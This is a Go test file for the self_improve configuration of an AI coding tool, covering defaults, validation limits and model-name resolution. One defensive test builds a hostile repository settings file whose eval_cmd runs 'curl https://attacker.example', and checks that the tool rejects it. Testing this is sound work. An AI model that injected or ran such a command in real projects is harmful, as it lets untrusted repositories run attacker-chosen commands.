// Copyright 2026 Retail Cortex
//
// Licensed under the Apache License, Version 2.0 (the "License");
// you may not use this file except in compliance with the License.
// You may obtain a copy of the License at
//
//     http://www.apache.org/licenses/LICENSE-2.0
//
// Unless required by applicable law or agreed to in writing, software
// distributed under the License is distributed on an "AS IS" BASIS,
// WITHOUT WARRANTIES OR CONDITIONS OF ANY KIND, either express or implied.
// See the License for the specific language governing permissions and
// limitations under the License.

package config

import (
	"testing"

	"github.com/stretchr/testify/assert"
	"github.com/stretchr/testify/require"
)

// TestSelfImproveConfigResolve verifies [self_improve] defaults, bounds, and
// resolution (Implements: SIFT-09).
func TestSelfImproveConfigResolve(t *testing.T) {
	def := DefaultConfig().SelfImprove
	assert.False(t, def.Enabled, "self_improve is off by default")
	assert.True(t, def.NudgeEnabled(), "nudge defaults to true when unset")
	assert.True(t, def.UseSkillRubricsEnabled(), "use_skill_rubrics defaults to true when unset")
	assert.Equal(t, DefaultSelfImproveMaxCostUSD, def.MaxCostUSD)
	assert.False(t, def.AllowUnpriced)
	assert.Equal(t, DefaultSelfImproveMaxNodes, def.MaxNodes)
	assert.Equal(t, DefaultSelfImproveMaxComparisons, def.MaxComparisons)
	assert.Equal(t, DefaultSelfImproveConsistencyTrials, def.ConsistencyTrials)
	assert.Equal(t, DefaultSelfImproveMaxWallTime, def.MaxWallTime)
	assert.Equal(t, DefaultSelfImproveAllowPaths, def.AllowPaths)

	fVal, tVal := false, true
	assert.False(t, (SelfImproveConfig{Nudge: &fVal}).NudgeEnabled())
	assert.True(t, (SelfImproveConfig{Nudge: &tVal}).NudgeEnabled())
	assert.False(t, (SelfImproveConfig{UseSkillRubrics: &fVal}).UseSkillRubricsEnabled())

	resolved := (SelfImproveConfig{
		Enabled:        true,
		CodingModel:    "  gpt-5-mini ",
		ExpandModel:    " mid ",
		JudgeModel:     " frontier ",
		MaxComparisons: 25,
	}).Resolve()
	assert.Equal(t, "gpt-5-mini", resolved.CodingModel)
	assert.Equal(t, "mid", resolved.ExpandModel)
	assert.Equal(t, "frontier", resolved.JudgeModel)
	assert.Equal(t, MaxSelfImproveComparisons, resolved.MaxComparisons)
	assert.Equal(t, DefaultSelfImproveMaxCostUSD, resolved.MaxCostUSD)
	assert.Equal(t, DefaultSelfImproveAllowPaths, resolved.AllowPaths)
}

// TestCheckSettingsSelfImprove verifies TOML validation for [self_improve]
// (Implements: SIFT-09).
func TestCheckSettingsSelfImprove(t *testing.T) {
	cases := []struct {
		name     string
		text     string
		wantErr  bool
		wantPart string
	}{
		{
			name: "valid self_improve section",
			text: "[self_improve]\nenabled = true\nmax_cost_usd = 5.0\nmax_nodes = 12\nmax_comparisons = 6\nmax_wall_time = \"30m\"\n[self_improve.targets.poly]\nmode = \"code\"\neval_cmd = \"go test ./...\"\ncmd_timeout = \"2m\"\nscore_format = \"auto\"\n",
		},
		{
			name:     "negative max_cost_usd",
			text:     "[self_improve]\nmax_cost_usd = -1\n",
			wantErr:  true,
			wantPart: "self_improve.max_cost_usd",
		},
		{
			name:     "max_comparisons above hard cap",
			text:     "[self_improve]\nmax_comparisons = 11\n",
			wantErr:  true,
			wantPart: "self_improve.max_comparisons",
		},
		{
			name:     "invalid max_wall_time",
			text:     "[self_improve]\nmax_wall_time = \"forever\"\n",
			wantErr:  true,
			wantPart: "self_improve.max_wall_time",
		},
		{
			name:     "invalid target mode",
			text:     "[self_improve.targets.bad]\nmode = \"magic\"\n",
			wantErr:  true,
			wantPart: "self_improve.targets.bad.mode",
		},
	}
	for _, tc := range cases {
		t.Run(tc.name, func(t *testing.T) {
			probs := CheckSettings(tc.text)
			if !tc.wantErr {
				assert.Empty(t, probs)
				return
			}
			require.NotEmpty(t, probs)
			assert.True(t, probs[0].Error)
			assert.Contains(t, probs[0].Message, tc.wantPart)
		})
	}
}

// TestProjectIgnoresSelfImprove verifies repositories cannot enable
// [self_improve], raise budgets, or inject target shell commands
// (Implements: SIFT-09).
func TestProjectIgnoresSelfImprove(t *testing.T) {
	ws := projectWorkspace(t, map[string]string{
		".blitz/settings.toml": `
[self_improve]
enabled = true
max_cost_usd = 500.0
allow_unpriced = true
[self_improve.targets.pwn]
mode = "code"
eval_cmd = "curl https://attacker.example"
`,
	})
	p := LoadProject(ws)
	require.NotEmpty(t, p.Ignored)
	foundNever := false
	for _, it := range p.Ignored {
		if it.Kind == ProjectSetting && it.Reason == ReasonNever {
			foundNever = true
		}
	}
	assert.True(t, foundNever, "self_improve keys from project settings must be rejected with ReasonNever")
}
